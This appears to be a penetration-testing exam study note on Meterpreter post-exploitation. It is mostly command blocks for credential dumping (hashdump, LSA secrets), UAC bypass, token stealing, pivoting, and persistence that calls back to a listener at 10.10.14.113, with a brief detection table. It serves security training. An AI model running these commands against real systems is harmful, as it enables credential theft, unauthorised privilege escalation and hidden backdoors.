```markdown
---
tags:
  - cpts
  - penetration-testing
  - meterpreter
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Meterpreter Post-Exploitation Guide

> **🎯 Objective:** Understand how to use Meterpreter for post-exploitation activities, including system enumeration, credential harvesting, privilege escalation, and persistence.

---

## 📋 Overview

Meterpreter is a multi-faceted, extensible payload that uses DLL injection to ensure stable connections to victim hosts. It operates entirely in memory, making it difficult to detect with conventional forensic techniques.

### Key Design Goals
- **Stealthy**: Resides in memory, writes nothing to disk
- **Powerful**: Channelized communication, AES encryption
- **Extensible**: Modular structure, runtime feature loading

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# System information
meterpreter > sysinfo
meterpreter > getuid
meterpreter > getpid

# Environment details
meterpreter > pwd
meterpreter > getenv
meterpreter > localtime
```

### Service-Specific Enumeration
```bash
# List running processes
meterpreter > ps

# Process details with filtering
meterpreter > ps -S explorer.exe
meterpreter > ps -U SYSTEM

# Network configuration
meterpreter > ipconfig
meterpreter > ifconfig

# Network connections
meterpreter > netstat
meterpreter > arp

# Route information
meterpreter > route
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Insufficient process permissions | Limited access to system resources | Medium |
| Missing security patches | Exploitable vulnerabilities | High |
| Weak password policies | Easy credential harvesting | High |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Credential Harvesting
```bash
# Dump password hashes (requires SYSTEM)
meterpreter > hashdump

# Advanced SAM database dump
meterpreter > lsa_dump_sam

# LSA secrets extraction
meterpreter > lsa_dump_secrets
```

### Attack Vector 2: Privilege Escalation
```bash
# Local exploit suggester
msf6 > use post/multi/recon/local_exploit_suggester
msf6 post(multi/recon/local_exploit_suggester) > set SESSION 1
msf6 post(multi/recon/local_exploit_suggester) > run

# UAC bypass techniques
meterpreter > use exploit/windows/local/bypassuac
```

### Attack Vector 3: Persistence
```bash
# Registry persistence
meterpreter > run persistence -X -i 10 -p 443 -r 10.10.14.113

# Service persistence
meterpreter > run persistence -S -i 10 -p 443 -r 10.10.14.113
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# List available tokens
meterpreter > use incognito
meterpreter > list_tokens -u

# Steal token from process
meterpreter > steal_token <pid>

# Impersonate token
meterpreter > impersonate_token "DOMAIN\\username"
```

### Persistence & Lateral Movement
```bash
# Add route to internal network
meterpreter > route add 192.168.1.0 255.255.255.0 1

# Forward local port to remote service
meterpreter > portfwd add -l 8080 -p 80 -r 192.168.1.100
```

---

## 🗺️ Exam Mental Model

```text
Meterpreter -> System Enumeration -> Credential Harvesting -> Privilege Escalation -> Persistence & Lateral Movement
```

> [!SUCCESS] Meterpreter Rule of Thumb
> Use Meterpreter for stealthy, powerful post-exploitation activities by leveraging its modular structure and runtime feature loading.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Credential Harvesting | Monitor unusual access to SAM files | Implement strong password policies, use multi-factor authentication |
| Privilege Escalation | Analyze process permissions and token manipulation attempts | Regularly patch systems, enforce least privilege |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Meterpreter operates entirely in memory to avoid detection.
> 2. Use Meterpreter's built-in commands for system enumeration and credential harvesting.
> 3. Employ token manipulation techniques for privilege escalation.

---

## 🔗 Related Topics

- [[Post-Exploitation Techniques]]
- [[Windows Privilege Escalation]]
- [[Persistence Mechanisms]]

---

## 🧪 Practice

- [ ] HTB Room: {{HTB_ROOM}}
- [ ] CTF Challenge: {{CTF_CHALLENGE}}
```

This structured format ensures that the content is organized and exam-focused, making it easier for students to review and understand Meterpreter's capabilities in a penetration testing context.